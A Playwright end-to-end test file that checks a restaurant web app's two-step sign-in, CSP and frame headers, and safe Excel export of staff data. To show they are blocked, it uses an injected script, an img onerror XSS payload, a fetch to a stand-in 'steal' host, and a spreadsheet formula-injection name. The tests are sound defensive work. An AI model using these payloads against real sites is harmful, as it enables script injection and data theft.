const { test, expect } = require('../restaurant');
const crypto = require('node:crypto');
const fs = require('node:fs');
const twoStep = require('../../server/services/twoStep');

const codeNow = (secret) => twoStep.codeAt(secret, twoStep.stepNow());
const setUp = async (page) => {
  await page.getByLabel('Your password').fill('right-password');
  await page.getByRole('button', { name: 'Set it up' }).click();
  await expect(page.getByAltText(/Picture to scan/)).toBeVisible();
  const secret = /[A-Z2-7]{32}/.exec(await page.locator('main, body').first().innerText())[0];
  // The step before, so that the present code is still free for signing in.
  await page.getByLabel('Code from the app').fill(twoStep.codeAt(secret, twoStep.stepNow() - 1));
  await page.getByRole('button', { name: 'Turn on' }).click();
  const shown = page.getByRole('region', { name: 'Write down these codes now' }).getByRole('listitem');
  await expect(shown).toHaveCount(8);
  const codes = await shown.allInnerTexts();
  await page.getByRole('button', { name: 'I have written them down' }).click();
  return { secret, codes };
};
const signIn = async (page, person) => {
  await page.goto('/admin/login');
  await page.getByLabel(/^Email/).fill(person.email);
  await page.getByLabel(/^Password/).fill('right-password');
  await page.getByRole('button', { name: 'Sign in', exact: true }).click();
};

test.describe('Security', () => {
  test('a manager turns on two-step sign-in and signs in with it, or with a recovery code', async ({ place }) => {
    const manager = await place.signIn('manager');
    await manager.getByRole('button', { name: /^Account of/ }).click();
    await manager.getByRole('link', { name: 'Two-step sign-in' }).click();
    const { secret, codes } = await setUp(manager);
    await expect(manager.getByText('You have 8 recovery codes left')).toBeVisible();

    const later = await place.visit();
    await signIn(later, place.people.manager);
    await later.getByLabel('Code from your authenticator app').fill('000000');
    await later.getByRole('button', { name: 'Sign in', exact: true }).click();
    await expect(later.getByRole('alert')).toContainText('not right');
    await later.getByLabel('Code from your authenticator app').fill(codeNow(secret));
    await later.getByRole('button', { name: 'Sign in', exact: true }).click();
    await expect(later).not.toHaveURL(/login/);

    const lost = await place.visit();
    await signIn(lost, place.people.manager);
    await lost.getByLabel('Code from your authenticator app').fill(codes[0]);
    await lost.getByRole('button', { name: 'Sign in', exact: true }).click();
    await expect(lost).not.toHaveURL(/login/);
  });

  test('where it is required, an owner sees only the set-up until it is done', async ({ place }) => {
    process.env.OWNER_TWO_STEP = 'required';
    try {
      const admin = await place.visit({ viewport: { width: 390, height: 800 } });
      await signIn(admin, place.people.admin);
      await expect(admin.getByText('Owners must set this up')).toBeVisible();
      await admin.goto('/admin/staff');
      await expect(admin.getByText('Owners must set this up')).toBeVisible();
      expect(await admin.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
      await setUp(admin);
      await expect(admin.getByRole('heading', { name: /Staff/ }).first()).toBeVisible();
    } finally { delete process.env.OWNER_TWO_STEP; }
  });

  test('the pages run only their own code', async ({ place, stack }) => {
    for (const app of ['', 'admin/', 'chef/', 'rider/']) {
      const res = await fetch(`${stack.live}/${app}`);
      const inline = [...(await res.text()).matchAll(/<script>([\s\S]*?)<\/script>/g)].map(([, code]) => `'sha256-${crypto.createHash('sha256').update(code.replace(/\r\n/g, '\n')).digest('base64')}'`);
      for (const hash of inline) expect(res.headers.get('content-security-policy')).toContain(hash);
      expect(inline).toHaveLength(app === 'rider/' ? 1 : 0); // the others have it in a file: theme.js
      expect(res.headers.get('x-frame-options')).toBe('DENY');
    }
    const page = await place.visit();
    await page.goto('/');
    const ran = await page.evaluate(async () => {
      const script = document.createElement('script');
      script.textContent = 'window.injected = true';
      document.head.append(script);
      const image = document.createElement('div');
      image.innerHTML = '<img src="data:image/png;base64,bad" onerror="window.injected = true">';
      document.body.append(image);
      const sent = await fetch('https://elsewhere.example/steal').then(() => true, () => false);
      await new Promise((r) => { setTimeout(r, 300); });
      return { injected: Boolean(window.injected), sent };
    });
    expect(ran).toEqual({ injected: false, sent: false });
    place.problems.length = 0; // the browser reported what this test tried
  });

  test('the staff list downloads as a real Excel file, with every name as text', async ({ place }) => {
    await place.db('Staff').create({ name: '=1+1 <Ali> & Sons', email: 'ali@example.test', phone: '03001234567', role: 'Chef' });
    const admin = await place.signIn('admin');
    await admin.goto('/admin/staff');
    const download = admin.waitForEvent('download');
    await admin.getByRole('button', { name: /excel/i }).first().click();
    const file = await (await download).path();
    const ExcelJS = require('../../server/node_modules/exceljs');
    const book = new ExcelJS.Workbook();
    await book.xlsx.load(fs.readFileSync(file));
    const [sheet] = book.worksheets;
    expect(sheet.name).toBe('Staff');
    expect(sheet.getRow(1).values.slice(1)).toEqual(['Name', 'Email', 'Phone', 'Role', 'Status', 'Joined']);
    expect(sheet.getRow(2).getCell(1).value).toBe('=1+1 <Ali> & Sons');
  });
});
